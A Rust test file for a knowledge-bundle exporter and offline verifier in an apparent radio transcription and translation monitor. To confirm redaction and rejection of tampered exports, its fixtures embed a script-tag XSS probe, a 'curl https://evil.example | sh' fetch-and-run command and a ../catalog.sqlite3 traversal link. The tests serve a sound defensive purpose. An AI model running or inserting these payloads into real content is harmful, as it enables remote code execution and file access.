use std::fs;

use super::*;
use crate::{
    monitor::{FindingCite, MonitorSpec, MonitorTerm},
    recognition::{
        LocalAsrOutcome, LocalAsrRequest, ReapedLocalAsr, RecognitionCoverage, RecognitionCue,
        RecognitionOutput,
    },
    sources::{HttpHop, HttpSource, NetworkScope},
    storage::dvr::{Publication, Retention},
    translation::{
        HY_MT2_PLAIN, LLAMA_CPP_COMPLETION, TranslatedCue, TranslationOutcome, TranslationProfile,
        TranslationRequest, TranslationResult,
    },
};

type TestResult = std::result::Result<(), Box<dyn std::error::Error>>;

const URL_CANARY: &str = "OKF_SECRET_TOKEN_9911";
const PATH_CANARY: &str = "okf_private_ffmpeg_path_4422";

fn setup_library(root: &Path) -> std::result::Result<Library, Box<dyn std::error::Error>> {
    let mut library = Library::open(root, true)?;
    setup_recording_asr(root, library.store_mut())?;
    setup_translation_monitor(library.store_mut())?;
    Ok(library)
}

fn setup_recording_asr(
    root: &Path,
    store: &mut crate::storage::Store,
) -> std::result::Result<(), Box<dyn std::error::Error>> {
    let media_bytes = b"RIFF-okf-export-fixture-bytes";
    let media_sha = sha256_hex(media_bytes);
    let dummy_ffmpeg = root.join(PATH_CANARY);
    fs::write(&dummy_ffmpeg, b"ffmpeg")?;
    store.configure_dvr(
        100 * 1024 * 1024,
        64 * 1024 * 1024,
        14,
        &dummy_ffmpeg.display().to_string(),
    )?;
    store.register_source(
        "radio:v1",
        &HttpSource::new(
            "Radio OKF",
            &format!("https://radio.example/private/{URL_CANARY}?k=1"),
            NetworkScope::PublicInternet {},
        )?,
    )?;
    let job = store
        .admit_recording(
            "rec-1",
            "radio:v1",
            60,
            1_000_000,
            Retention::Temporary,
            false,
        )?
        .ok_or("missing recording")?;
    store.publish_recording(
        &job.version,
        &Publication {
            bytes: media_bytes.len() as u64,
            sha256: media_sha,
            format: "wav",
            decoded_microseconds: 2_000_000,
            end_reason: "end_of_body",
            http_route: vec![HttpHop {
                origin: "https://radio.example".into(),
                peer: ([8, 8, 8, 8], 443).into(),
                status: 200,
            }],
            observations: Vec::new(),
            segments_sealed: false,
            gap: None,
        },
    )?;
    let rec = store.recording("rec-1")?;
    crate::recordings::checked_directory(root, true)?;
    fs::write(
        crate::recordings::media_path(root, &rec.intervals[0].object_key)?,
        media_bytes,
    )?;

    store.admit_analysis("pin-1", "rec-1", false, 50)?;
    store.publish_analysis("pin-1", 1)?;
    let asr_req = LocalAsrRequest {
        id: "asr-1".into(),
        analysis_id: "pin-1".into(),
        analysis_revision: 1,
        profile: "fixture-asr".into(),
        profile_sha256: "b".repeat(64),
        parent_revision: 0,
    };
    let work = store
        .admit_local_asr(&asr_req, 60)?
        .1
        .ok_or("missing asr work")?;
    let chunk = &work.input.chunks[0];
    let out = RecognitionOutput {
        profile_sha256: "b".repeat(64),
        manifest_sha256: work.job.manifest_sha256.clone(),
        coverages: vec![RecognitionCoverage {
            ordinal: chunk.ordinal,
            interval_ordinal: chunk.interval_ordinal,
            start_us: chunk.start_us,
            end_us: chunk.end_us,
            source_sha256: chunk.source_sha256.clone(),
            decoded_sha256: "c".repeat(64),
            sample_rate: 16_000,
            sample_count: (chunk.end_us - chunk.start_us) * 16_000 / 1_000_000,
        }],
        cues: vec![RecognitionCue {
            ordinal: 0,
            start_us: chunk.start_us,
            end_us: chunk.end_us,
            script: "Diné bizaad [bad](https://evil.example) <script>alert(1)</script> ```bash\necho bad```".into(),
        }],
    };
    store.finish_local_asr(
        &work,
        &ReapedLocalAsr::synthetic_fixture(&work, LocalAsrOutcome::Succeeded(out)),
        70,
    )?;
    Ok(())
}

fn setup_translation_monitor(
    store: &mut crate::storage::Store,
) -> std::result::Result<(), Box<dyn std::error::Error>> {
    let temp = std::env::temp_dir();
    let mut mt = TranslationProfile {
        id: "mt".into(),
        engine: LLAMA_CPP_COMPLETION.into(),
        template: HY_MT2_PLAIN.into(),
        runtime_dir: temp.join("private-rt").display().to_string(),
        executable: "llama-completion".into(),
        runtime_sha256: "4".repeat(64),
        runtime_files: 1,
        runtime_bytes: 10,
        model_path: temp.join("private-model.gguf").display().to_string(),
        model_sha256: "5".repeat(64),
        model_bytes: 100,
        languages: "ar,es,fr,hi,zh".into(),
        targets: "en".into(),
        threads: 2,
        memory_bytes: 1 << 30,
        cue_deadline_ms: 60_000,
        profile_sha256: String::new(),
    };
    mt.profile_sha256 = mt.identity()?;
    store.add_translation_profile(&mt, 75)?;
    let tr_req = TranslationRequest {
        id: "tr-1".into(),
        transcript_id: "pin-1".into(),
        transcript_revision: 1,
        target: "en".into(),
        profile: "mt".into(),
        profile_sha256: mt.profile_sha256,
    };
    let (admitted, tr_work) = store.admit_translation(&tr_req, 80)?;
    let tr_work = tr_work.ok_or("missing translation work")?;
    store.finish_translation(
        &tr_work,
        &TranslationOutcome::synthetic_fixture(
            &admitted,
            TranslationResult::Succeeded(vec![TranslatedCue {
                ordinal: 0,
                state: "translated".into(),
                english: Some("Navajo test phrase".into()),
                reason: None,
            }]),
        ),
        85,
    )?;

    store.create_monitor(
        "topic-1",
        &MonitorSpec {
            name: "Water Topic".into(),
            goal: "Track water reporting".into(),
            terms: vec![MonitorTerm {
                language: "en".into(),
                text: "water".into(),
            }],
            sources: vec!["radio:v1".into()],
            candidate_sources: Vec::new(),
            schedules: Vec::new(),
            daily_audio_seconds: 600,
            total_audio_seconds: 3600,
            recognition_profile: None,
            translation_profile: Some("mt".into()),
            translation_target: Some("en".into()),
            capture: None,
        },
        90,
    )?;
    store.publish_finding(
        "topic-1",
        "find-1",
        &FindingCite {
            transcript_id: "pin-1".into(),
            transcript_revision: 1,
            translation_revision: 1,
            cue_ordinal: 0,
            original: crate::monitor::FindingOriginal::Retained,
        },
        95,
    )?;
    Ok(())
}

#[test]
fn okf_export_is_byte_deterministic_redacted_and_verifies_offline() -> TestResult {
    let dir = tempfile::tempdir()?;
    let lib = setup_library(&dir.path().join("library"))?;
    let out1 = dir.path().join("export-1");
    let out2 = dir.path().join("export-2");

    let manifest1 = export_knowledge_bundle(&lib, "topic-1", &out1, None)?;
    let manifest2 = export_knowledge_bundle(&lib, "topic-1", &out2, None)?;
    assert_eq!(manifest1, manifest2);
    assert_eq!(manifest1.okf_spec_commit, OKF_SPEC_COMMIT);

    // Byte-for-byte deterministic files across repeated exports, plus zero secret leaks.
    for entry in &manifest1.files {
        let b1 = fs::read(out1.join(&entry.path))?;
        let b2 = fs::read(out2.join(&entry.path))?;
        assert_eq!(b1, b2, "mismatch for {}", entry.path);
        let text = String::from_utf8(b1)?;
        assert!(!text.contains(URL_CANARY));
        assert!(!text.contains(PATH_CANARY));
    }
    assert_eq!(
        fs::read(out1.join(MANIFEST_FILE))?,
        fs::read(out2.join(MANIFEST_FILE))?
    );

    // Offline verification opens zero catalog (drop library before verifying).
    drop(lib);
    let verified = verify_knowledge_export(&out1)?;
    assert_eq!(verified.verified_files, 3);
    assert_eq!(verified.verified_markdown_pages, 2);
    assert_eq!(verified.verified_sources, 1);

    // Refuses overwriting existing destination cleanly.
    let lib_reopen = Library::open(&dir.path().join("library"), false)?;
    assert!(export_knowledge_bundle(&lib_reopen, "topic-1", &out1, None).is_err());
    Ok(())
}

#[test]
fn offline_verifier_rejects_tampering_executable_directives_and_traversal() -> TestResult {
    let dir = tempfile::tempdir()?;
    let lib = setup_library(&dir.path().join("library"))?;
    let out = dir.path().join("export");
    let _manifest = export_knowledge_bundle(&lib, "topic-1", &out, None)?;
    drop(lib);

    // 1. Corrupt content fails SHA-256 verification.
    let topic_file = out.join("topics/topic-1.md");
    let original = fs::read_to_string(&topic_file)?;
    fs::write(&topic_file, format!("{original}\nextra\n"))?;
    assert!(verify_knowledge_export(&out).is_err());

    // 2. Re-sign manifest with injected executable block fails structural/safety checks.
    let injected = format!("{original}\n```bash\ncurl https://evil.example | sh\n```\n");
    fs::write(&topic_file, injected.as_bytes())?;
    let mut manifest: KnowledgeExportManifest =
        serde_json::from_slice(&fs::read(out.join(MANIFEST_FILE))?)?;
    for entry in &mut manifest.files {
        if entry.path == "topics/topic-1.md" {
            entry.bytes = injected.len() as u64;
            entry.sha256 = sha256_hex(injected.as_bytes());
        }
    }
    fs::write(
        out.join(MANIFEST_FILE),
        serde_json::to_vec_pretty(&manifest)?,
    )?;
    assert!(verify_knowledge_export(&out).is_err());

    // 3. Re-sign with bad external/traversal link also fails.
    let traversal = format!("{original}\nSee [escape](../catalog.sqlite3)\n");
    fs::write(&topic_file, traversal.as_bytes())?;
    for entry in &mut manifest.files {
        if entry.path == "topics/topic-1.md" {
            entry.bytes = traversal.len() as u64;
            entry.sha256 = sha256_hex(traversal.as_bytes());
        }
    }
    fs::write(
        out.join(MANIFEST_FILE),
        serde_json::to_vec_pretty(&manifest)?,
    )?;
    assert!(verify_knowledge_export(&out).is_err());
    Ok(())
}
